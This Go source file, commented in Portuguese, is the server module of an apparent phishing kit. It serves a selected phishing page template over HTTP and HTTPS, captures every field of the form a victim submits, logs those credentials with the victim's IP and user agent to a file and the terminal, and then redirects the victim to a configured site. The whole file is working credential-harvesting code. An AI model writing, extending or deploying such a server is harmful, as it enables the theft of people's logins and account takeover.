package server

import (
	"fmt"
	"html/template"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// Config armazena a configuracao do servidor
type Config struct {
	Port     int
	TLSPort  int
	Template string
	LogFile  string
	CertFile string
	KeyFile  string
	Redirect string
}

// logMutex protege escrita concorrente no arquivo de log
var logMutex sync.Mutex

// Start inicia o servidor HTTP e opcionalmente HTTPS
func Start(cfg Config) error {
	mux := http.NewServeMux()

	// Rota principal serve a pagina de phishing
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodGet {
			servePage(w, r, cfg)
		} else if r.Method == http.MethodPost {
			captureCredentials(w, r, cfg)
		}
	})

	// Rota para assets estaticos (css, imagens)
	mux.HandleFunc("/static/", func(w http.ResponseWriter, r *http.Request) {
		http.StripPrefix("/static/", http.FileServer(http.Dir("templates/static"))).ServeHTTP(w, r)
	})

	// Inicia HTTPS em goroutine separada se certificado foi fornecido
	if cfg.CertFile != "" && cfg.KeyFile != "" {
		go func() {
			addr := fmt.Sprintf(":%d", cfg.TLSPort)
			if err := http.ListenAndServeTLS(addr, cfg.CertFile, cfg.KeyFile, mux); err != nil {
				fmt.Printf("\033[0;31m[ERRO] HTTPS: %v\033[0m\n", err)
			}
		}()
	}

	addr := fmt.Sprintf(":%d", cfg.Port)
	return http.ListenAndServe(addr, mux)
}

// servePage renderiza o template de phishing selecionado
func servePage(w http.ResponseWriter, r *http.Request, cfg Config) {
	templateFile := getTemplatePath(cfg.Template)

	tmpl, err := template.ParseFiles(templateFile)
	if err != nil {
		fmt.Printf("\033[0;31m[ERRO] Template nao encontrado: %s\033[0m\n", templateFile)
		http.Error(w, "Pagina nao encontrada", http.StatusNotFound)
		return
	}

	// Dados que podem ser usados no template
	data := map[string]string{
		"Year": fmt.Sprintf("%d", time.Now().Year()),
	}

	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	tmpl.Execute(w, data)

	// Log do acesso
	logAccess(cfg.LogFile, r, "PAGE_VIEW")
}

// captureCredentials processa o POST com as credenciais e redireciona
func captureCredentials(w http.ResponseWriter, r *http.Request, cfg Config) {
	r.ParseForm()

	// Extrai todos os campos do formulario
	var fields []string
	for key, values := range r.Form {
		for _, v := range values {
			fields = append(fields, fmt.Sprintf("%s=%s", key, v))
		}
	}

	// Monta a entrada de log
	entry := fmt.Sprintf("[%s] IP=%s | UserAgent=%s | %s",
		time.Now().Format("2006-01-02 15:04:05"),
		getClientIP(r),
		r.UserAgent(),
		strings.Join(fields, " | "),
	)

	// Salva no arquivo de log
	logMutex.Lock()
	defer logMutex.Unlock()

	f, err := os.OpenFile(cfg.LogFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		fmt.Printf("\033[0;31m[ERRO] Falha ao salvar log: %v\033[0m\n", err)
		http.Redirect(w, r, cfg.Redirect, http.StatusFound)
		return
	}
	defer f.Close()

	f.WriteString(entry + "\n")

	// Exibe no terminal
	fmt.Printf("\033[0;32m[CAPTURA] %s\033[0m\n", entry)

	// Redireciona a vitima para URL configurada
	http.Redirect(w, r, cfg.Redirect, http.StatusFound)
}

// logAccess registra acessos a pagina
func logAccess(logFile string, r *http.Request, action string) {
	entry := fmt.Sprintf("[%s] %s | IP=%s | UserAgent=%s | Path=%s",
		time.Now().Format("2006-01-02 15:04:05"),
		action,
		getClientIP(r),
		r.UserAgent(),
		r.URL.Path,
	)

	logMutex.Lock()
	defer logMutex.Unlock()

	f, err := os.OpenFile(logFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	f.WriteString(entry + "\n")
}

// getClientIP extrai o IP real do cliente considerando proxies
func getClientIP(r *http.Request) string {
	// Checa headers de proxy primeiro
	forwarded := r.Header.Get("X-Forwarded-For")
	if forwarded != "" {
		return strings.Split(forwarded, ",")[0]
	}

	realIP := r.Header.Get("X-Real-IP")
	if realIP != "" {
		return realIP
	}

	return r.RemoteAddr
}

// getTemplatePath retorna o caminho do arquivo de template
func getTemplatePath(name string) string {
	// Procura primeiro no diretorio de templates
	candidates := []string{
		filepath.Join("templates", name+".html"),
		filepath.Join("templates", name, "index.html"),
	}

	for _, path := range candidates {
		if _, err := os.Stat(path); err == nil {
			return path
		}
	}

	// Fallback para template generico
	return filepath.Join("templates", "generic.html")
}
